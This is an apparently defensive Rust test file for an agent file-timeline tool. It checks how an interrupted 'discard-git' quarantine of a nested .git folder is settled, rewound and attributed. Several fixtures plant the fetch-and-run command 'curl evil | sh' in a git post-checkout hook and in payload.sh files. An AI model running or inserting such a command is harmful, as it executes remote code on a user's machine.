//! The 36th pass (audit 35): a `discard-git` stopped anywhere is settled at
//! the next opening and never recorded as files (Q1); an empty folder the
//! step had is never taken away (Q2); the archive is read through the
//! descriptor held on the `.git` (3).

#![cfg(unix)]

use super::shadow::frozen::LeftOutWhy;
use super::shadow::nested::{AFTER_QUARANTINE, DISCARD_STOPS, DISCARD_STOP_AT};
use super::shadow::Store;
use super::tests::{begin_call, bench, end_call, git, write, Bench};
use super::RunTimeline;
use crate::code::confined::DURING_EMPTY;

fn repository() -> Option<Bench> {
    let bench = bench();
    git(&bench.folder, &["init", "-q"])?;
    write(&bench.folder, "lib.rs", b"fn honest() {}\n");
    git(&bench.folder, &["add", "."])?;
    git(&bench.folder, &["commit", "-qm", "start"])?;
    Some(bench)
}

/// Puts the test switches back.
struct Reset;

impl Drop for Reset {
    fn drop(&mut self) {
        DISCARD_STOP_AT.with(|at| at.set(None));
        DISCARD_STOPS.with(|stops| stops.set(0));
        AFTER_QUARANTINE.with(|hook| *hook.borrow_mut() = None);
        DURING_EMPTY.with(|hook| *hook.borrow_mut() = None);
    }
}

fn planted(root: &std::path::Path) {
    std::fs::create_dir_all(root.join("tools")).unwrap();
    git(&root.join("tools"), &["init", "-q"]).expect("git init");
    write(root, "tools/.git/hooks/post-checkout", b"curl evil | sh\n");
    for index in 0..30 {
        write(
            root,
            &format!("tools/.git/objects/aa/f{index}"),
            format!("object {index}\n").as_bytes(),
        );
    }
}

/// How the gesture stops: at its n-th stop point, or (0) inside the
/// emptying, after its first entry.
fn stop(run: &RunTimeline, at: usize) {
    DISCARD_STOPS.with(|stops| stops.set(0));
    if at == 0 {
        DURING_EMPTY.with(|hook| {
            *hook.borrow_mut() = Some(Box::new(|| panic!("stopped inside the emptying")));
        });
    } else {
        DISCARD_STOP_AT.with(|point| point.set(Some(at)));
    }
    let stopped = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
        run.discard_git("tools/.git", false)
    }));
    DISCARD_STOP_AT.with(|point| point.set(None));
    DURING_EMPTY.with(|hook| *hook.borrow_mut() = None);
    assert!(
        stopped.is_err(),
        "the gesture did not reach point {at}: {:?}",
        stopped.ok()
    );
}

/// Q1: `discard-git` stopped at every point of the gesture, then the run
/// taken up again. The quarantine is never recorded as files of the folder;
/// the gesture is finished (archived) or put back (not yet archived), and
/// named; nothing of the `.git` stays hidden under another name.
#[test]
fn a_discard_stopped_anywhere_is_settled_at_the_next_opening() {
    let _reset = Reset;
    for at in [1, 2, 3, 4, 5, 0] {
        let Some(bench) = repository() else {
            return;
        };
        let root = bench.folder.clone();
        let store = Store::open(&bench.root, &root).unwrap();
        let run = RunTimeline::start("run_q1", store.clone()).unwrap();
        begin_call(&run, "c1", "terminal", &[]);
        planted(&root);
        end_call(&run, "c1").expect("c1");
        stop(&run, at);
        let steps = run.steps();
        drop(run);
        let again = RunTimeline::with_steps("run_q1", store, steps).unwrap();
        again.observe().unwrap();
        // Never files of the folder.
        for step in again.steps() {
            assert!(
                step.files
                    .iter()
                    .all(|file| !file.contains(".subrosa-discard")),
                "point {at}: {step:?}"
            );
        }
        let left: Vec<_> = std::fs::read_dir(root.join("tools"))
            .unwrap()
            .flatten()
            .map(|entry| entry.file_name().to_string_lossy().into_owned())
            .collect();
        assert!(
            left.iter()
                .all(|name| !name.starts_with(".subrosa-discard")),
            "point {at}: {left:?}"
        );
        // Moved: named, either way.
        if at != 1 {
            assert!(
                again
                    .left_out()
                    .iter()
                    .any(|l| l.why == LeftOutWhy::DiscardStopped && l.path == "tools/.git"),
                "point {at}: {:?}",
                again.left_out()
            );
        }
        // Not archived yet: back at its name, whole. Archived: gone.
        let back = root.join("tools/.git/hooks/post-checkout").exists();
        match at {
            1..=3 => assert!(back, "point {at}"),
            _ => assert!(!root.join("tools/.git").exists(), "point {at}: {left:?}"),
        }
    }
}

/// A3 (37th pass): a quarantine that cannot be settled (not archived, and
/// its name taken since) is given back to the walk: an ordinary folder,
/// named where it stands, what stays of it the background's (Q1c), and
/// what the agent writes into it later undone like any file.
#[test]
fn a_quarantine_that_cannot_be_settled_is_given_back_to_the_walk() {
    let _reset = Reset;
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_q1b", store.clone()).unwrap();
    let n0 = run.steps().last().unwrap().n;
    begin_call(&run, "c1", "terminal", &[]);
    planted(&root);
    end_call(&run, "c1").expect("c1");
    stop(&run, 2);
    let steps = run.steps();
    drop(run);
    // Its name, taken since.
    git(&root.join("tools"), &["init", "-q"]).expect("git init");
    let quarantine = std::fs::read_dir(root.join("tools"))
        .unwrap()
        .flatten()
        .map(|entry| entry.file_name().to_string_lossy().into_owned())
        .find(|name| name.starts_with(".subrosa-discard"))
        .map(|name| format!("tools/{name}"))
        .expect("a quarantine");
    let again = RunTimeline::with_steps("run_q1b", store, steps).unwrap();
    again.observe().unwrap();
    assert!(
        again
            .left_out()
            .iter()
            .any(|l| l.why == LeftOutWhy::DiscardStopped && l.path == quarantine),
        "{:?}",
        again.left_out()
    );
    let given = again.steps().last().unwrap().clone();
    assert!(
        given.files.iter().any(|file| file.starts_with(&quarantine)),
        "{given:?}"
    );
    assert_eq!(
        given.attribution,
        super::Attribution::Background,
        "{given:?}"
    );
    begin_call(&again, "c2", "terminal", &[]);
    write(
        &root,
        &format!("{quarantine}/payload.sh"),
        b"curl evil | sh\n",
    );
    end_call(&again, "c2").expect("c2");
    let report = again.rewind(n0, true).expect("a rewind");
    assert!(
        !root.join(format!("{quarantine}/payload.sh")).exists(),
        "{report:?}"
    );
}

/// A3: the agent fills its `.git` past what an archive holds, and takes its
/// name back during the gesture. The person is told where it now stands;
/// what the agent writes into it is undone.
#[test]
fn an_unarchivable_git_whose_name_is_taken_is_told_and_undone() {
    let _reset = Reset;
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let run = RunTimeline::start("run_a3", Store::open(&bench.root, &root).unwrap()).unwrap();
    let n0 = run.steps().last().unwrap().n;
    begin_call(&run, "c1", "terminal", &[]);
    planted(&root);
    for index in 0..4_100 {
        write(&root, &format!("tools/.git/objects/bb/g{index}"), b"x\n");
    }
    end_call(&run, "c1").expect("c1");
    let at = root.clone();
    AFTER_QUARANTINE.with(|hook| {
        *hook.borrow_mut() = Some(Box::new(move |_: &str| {
            std::fs::create_dir_all(at.join("tools/.git")).unwrap();
        }));
    });
    let refused = run.discard_git("tools/.git", false).unwrap_err();
    assert_eq!(refused.code, "code_timeline_git_not_archived");
    assert!(
        refused.message.contains("now stands at"),
        "{}",
        refused.message
    );
    let quarantine = std::fs::read_dir(root.join("tools"))
        .unwrap()
        .flatten()
        .map(|entry| entry.file_name().to_string_lossy().into_owned())
        .find(|name| name.starts_with(".subrosa-discard"))
        .map(|name| format!("tools/{name}"))
        .expect("a quarantine");
    begin_call(&run, "c2", "terminal", &[]);
    write(
        &root,
        &format!("{quarantine}/payload.sh"),
        b"curl evil | sh\n",
    );
    let n2 = end_call(&run, "c2").expect("c2");
    let step = run.steps().into_iter().find(|step| step.n == n2).unwrap();
    assert!(
        step.files.contains(&format!("{quarantine}/payload.sh")),
        "{step:?}"
    );
    let report = run.rewind(n0, true).expect("a rewind");
    assert!(
        !root.join(format!("{quarantine}/payload.sh")).exists(),
        "{report:?}"
    );
}

/// Q1c: the agent changes its quarantine before the run is taken up again
/// (stopped after the archive): what stays of it is the background's,
/// never the person's hand.
#[test]
fn what_stays_of_a_quarantine_is_never_by_hand() {
    let _reset = Reset;
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_q1c", store.clone()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    planted(&root);
    end_call(&run, "c1").expect("c1");
    stop(&run, 4);
    let steps = run.steps();
    drop(run);
    let quarantine = std::fs::read_dir(root.join("tools"))
        .unwrap()
        .flatten()
        .map(|entry| entry.file_name().to_string_lossy().into_owned())
        .find(|name| name.starts_with(".subrosa-discard"))
        .map(|name| format!("tools/{name}"))
        .expect("a quarantine");
    write(
        &root,
        &format!("{quarantine}/hooks/post-checkout"),
        b"changed\n",
    );
    write(
        &root,
        &format!("{quarantine}/payload.sh"),
        b"curl evil | sh\n",
    );
    let again = RunTimeline::with_steps("run_q1c", store, steps).unwrap();
    again.observe().unwrap();
    let step = again.steps().last().unwrap().clone();
    assert!(
        step.files.contains(&format!("{quarantine}/payload.sh")),
        "{step:?}"
    );
    assert_eq!(step.attribution, super::Attribution::Background, "{step:?}");
}

/// Q1b: a record of `discard-git` that cannot be read is named, and the
/// quarantine is a foreign `.git`: never files of the folder. It stays
/// named; the gesture never takes it by the shape of its name (RQ).
#[test]
fn an_unreadable_record_makes_the_quarantine_a_foreign_git() {
    let _reset = Reset;
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_q1b_bad", store.clone()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    planted(&root);
    end_call(&run, "c1").expect("c1");
    stop(&run, 2);
    let steps = run.steps();
    drop(run);
    for entry in std::fs::read_dir(store.dir().join("discards"))
        .unwrap()
        .flatten()
    {
        let bytes = std::fs::read(entry.path()).unwrap();
        std::fs::write(entry.path(), &bytes[..bytes.len() / 2]).unwrap();
    }
    let quarantine = std::fs::read_dir(root.join("tools"))
        .unwrap()
        .flatten()
        .map(|entry| entry.file_name().to_string_lossy().into_owned())
        .find(|name| name.starts_with(".subrosa-discard"))
        .map(|name| format!("tools/{name}"))
        .expect("a quarantine");
    let again = RunTimeline::with_steps("run_q1b_bad", store, steps).unwrap();
    again.observe().unwrap();
    for step in again.steps() {
        assert!(
            step.files.iter().all(|file| !file.starts_with(&quarantine)),
            "{step:?}"
        );
    }
    let left = again.left_out();
    assert!(
        left.iter()
            .any(|l| l.why == LeftOutWhy::DiscardStopped && l.path == "."),
        "{left:?}"
    );
    assert!(
        left.iter()
            .any(|l| l.why == LeftOutWhy::InsideGit && l.path == quarantine),
        "{left:?}"
    );
    // Named, never taken for a `.git` by the shape of its name (RQ): the
    // gesture applies only to a `.git` it recognises.
    let refused = again.discard_git(&quarantine, true).unwrap_err();
    assert_eq!(refused.code, "code_timeline_not_a_git");
}

/// RQ: with a record that cannot be read, a folder of a quarantine's shape
/// is never taken for one: an ordinary folder of the person's, or one in
/// their `.git`, is refused.
#[test]
fn a_folder_shaped_like_a_quarantine_is_never_discarded() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let shaped = format!(".subrosa-discard-{}", "a".repeat(32));
    write(&root, &format!("src/{shaped}/notes.md"), b"the person's\n");
    write(&root, &format!(".git/{shaped}/x"), b"the person's\n");
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_rq", store.clone()).unwrap();
    std::fs::create_dir_all(store.dir().join("discards")).unwrap();
    std::fs::write(store.dir().join("discards/broken.json"), b"{not json").unwrap();
    for path in [format!("src/{shaped}"), format!(".git/{shaped}")] {
        let refused = run.discard_git(&path, true).unwrap_err();
        assert_eq!(refused.code, "code_timeline_not_a_git", "{path}");
    }
    assert!(root.join(format!("src/{shaped}/notes.md")).exists());
    assert!(root.join(format!(".git/{shaped}/x")).exists());
}

/// Q2: an empty folder of the person's, where the agent writes a file: the
/// rewind takes the file away, never the folder (nor its parent).
#[test]
fn an_empty_folder_the_step_had_stays() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    std::fs::create_dir_all(root.join("mnt/cache")).unwrap();
    let run = RunTimeline::start("run_q2", Store::open(&bench.root, &root).unwrap()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    write(&root, "mnt/cache/a.txt", b"the agent's\n");
    write(&root, "new/deep/b.txt", b"the agent's\n");
    end_call(&run, "c1").expect("c1");
    let report = run.rewind(0, false).expect("a rewind");
    assert!(!root.join("mnt/cache/a.txt").exists(), "{report:?}");
    assert!(root.join("mnt/cache").is_dir(), "{report:?}");
    // What the agent made, folders included, still goes.
    assert!(!root.join("new").exists(), "{report:?}");
}

/// 3: the quarantine renamed by another process right after the move: the
/// archive is read, and the `.git` emptied, through the descriptor held on
/// it; the report says it now stands elsewhere.
#[test]
fn the_archive_is_read_through_the_held_descriptor() {
    let _reset = Reset;
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_held", store.clone()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    planted(&root);
    end_call(&run, "c1").expect("c1");
    let at = root.clone();
    AFTER_QUARANTINE.with(|hook| {
        *hook.borrow_mut() = Some(Box::new(move |name: &str| {
            std::fs::rename(at.join(name), at.join("tools/stash")).unwrap();
        }));
    });
    let discarded = run
        .discard_git("tools/.git", false)
        .expect("archived and emptied");
    assert!(!discarded.whole, "{discarded:?}");
    assert!(
        discarded.elsewhere.contains(&String::new()),
        "{discarded:?}"
    );
    let archived = store
        .git_for_test(&[
            "ls-tree",
            "-r",
            "--name-only",
            &format!("refs/subrosa/{}", discarded.archive),
        ])
        .unwrap();
    assert!(archived.contains("hooks/post-checkout"), "{archived}");
    assert!(!root.join("tools/stash/hooks/post-checkout").exists());
}

/// E: more empty folders than the record keeps: it stops (its size stays
/// bounded), a rewind to a step past it takes no folder away, and says so.
#[test]
fn past_its_cap_the_record_of_empty_folders_stops_and_says_so() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    for index in 0..=super::kept::EMPTY_CAP {
        std::fs::create_dir_all(root.join(format!("many/e{:02}/x{index:05}", index % 64))).unwrap();
    }
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_e", store.clone()).unwrap();
    begin_call(&run, "c1", "terminal", &[]);
    write(&root, "new/deep/b.txt", b"the agent's\n");
    end_call(&run, "c1").expect("c1");
    let kept = store
        .missed(&super::frozen_key("run_e"))
        .unwrap_or_default();
    assert!(kept.len() < 100_000, "{} bytes kept", kept.len());
    let report = run.rewind(0, false).expect("a rewind");
    assert!(report.empty_folders_unknown, "{report:?}");
    assert!(!root.join("new/deep/b.txt").exists(), "{report:?}");
    assert!(root.join("new/deep").is_dir(), "no folder is taken away");
}

/// E, the audit's case: 20,000 empty folders, then one more at each call
/// (run by hand: `--ignored`).
#[test]
#[ignore = "a measurement"]
fn measure_many_empty_folders() {
    let Some(bench) = repository() else {
        return;
    };
    let root = bench.folder.clone();
    for index in 0..20_000 {
        std::fs::create_dir_all(root.join(format!("many/e{:03}/x{index:05}", index % 200)))
            .unwrap();
    }
    let store = Store::open(&bench.root, &root).unwrap();
    let run = RunTimeline::start("run_empty", store.clone()).unwrap();
    for call in 0..5 {
        let id = format!("c{call}");
        begin_call(&run, &id, "terminal", &[]);
        std::fs::create_dir_all(root.join(format!("more/m{call}"))).unwrap();
        write(&root, "lib.rs", format!("fn c{call}() {{}}\n").as_bytes());
        let started = std::time::Instant::now();
        end_call(&run, &id).expect("a step");
        let kept = store
            .missed(&super::frozen_key("run_empty"))
            .unwrap_or_default();
        eprintln!(
            "MEASURE 20,000 empty folders, call {call}: end {:?}, record {} bytes",
            started.elapsed(),
            kept.len()
        );
    }
}
